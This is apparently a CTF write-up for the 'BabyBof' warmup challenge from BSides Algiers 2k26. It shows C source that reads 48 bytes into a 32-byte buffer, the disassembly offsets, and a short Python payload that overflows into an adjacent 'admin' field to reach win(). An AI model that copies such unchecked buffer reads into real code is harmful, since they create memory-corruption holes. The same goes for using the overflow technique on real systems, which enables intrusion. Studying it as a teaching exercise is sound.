---
title: "Overflow into the next variable | BSides Algiers 2k26 BabyBof writeup"
summary: "An intro stack overflow challenge that reads 48 bytes into a 32-byte name. Without touching the return address, I overwrote the neighboring variable admin with a nonzero value to make it call win()."
comment: "You don't even need to reach the return address. Overwriting the variable next door is enough to win. Probably the cleanest introduction to overflows there is."
---

A writeup of "BabyBof", a warmup / pwn challenge from BSides Algiers 2k26 CTF. A stack overflow overwrites a neighboring variable, not the return address.

> Only admins get the flag. Tell me your name.

- Connection: `nc warmup-baby-bof.challenges.bsides.shellmates.club 12002`
- Files: `chall` (x86-64 ELF, PIE enabled), `main.c`, `Dockerfile`
- Flag: `shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}`

## First look

```c
struct user {
    char name[32];
    int admin;
};

int main(void) {
    ...
    struct user u = {0};

    printf("Name: ");
    read(0, u.name, 48);        // reads 48 bytes into a 32-byte name

    if (u.admin)
        win();                  // prints flag.txt
    puts("Admins only.");
    return 0;
}
```

It is built with `gcc -fno-stack-protector main.c -o chall`. There is no canary, but PIE (address randomization) is enabled.

## The hole

`admin` sits right after `name[32]`, and `read` reads up to 48 bytes. That is 16 bytes too many, so you can write `admin`. If `admin` is nonzero, `win()` is called.

## Attack

1. Check the layout inside the struct with the disassembly.

   ```
   1323: leaq  -0x30(%rbp), %rax     ← u.name is at rbp-0x30
   1327: movl  $0x30, %edx
   ...
   1339: movl  -0x10(%rbp), %eax     ← u.admin is at rbp-0x10
   133c: testl %eax, %eax
   133e: je    ...
   1340: callq win
   ```

   The distance between `name` and `admin` is 0x30 − 0x10 = **32 bytes**. There is no padding between them.

2. Send 32 `A`s followed by 4 nonzero bytes.

   ```python
   payload = b"A" * 32 + b"\x01\x00\x00\x00"
   ```

3. `if (u.admin)` is true, and `win()` prints the flag.

The return address is not touched, so PIE does not matter.

## Result

```
Name: shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
```

## Takeaways

- An overflow does not only target the return address. When overwriting a neighboring variable is enough, the challenge is easier because you do not need to know any addresses.
- As in BabyRet2Win, check the distance in the disassembly, not from the numbers in the source.

## Note: how I found the connection info

The distributed zip did not include the connection info. Looking up host names with `dig` returns the same IP for any name (a wildcard), so guessing names does not work. I got `nc warmup-baby-bof… 12002` from the challenge info on the CTF page (CTFd). I did not brute-force ports, since that can easily break the CTF rules.
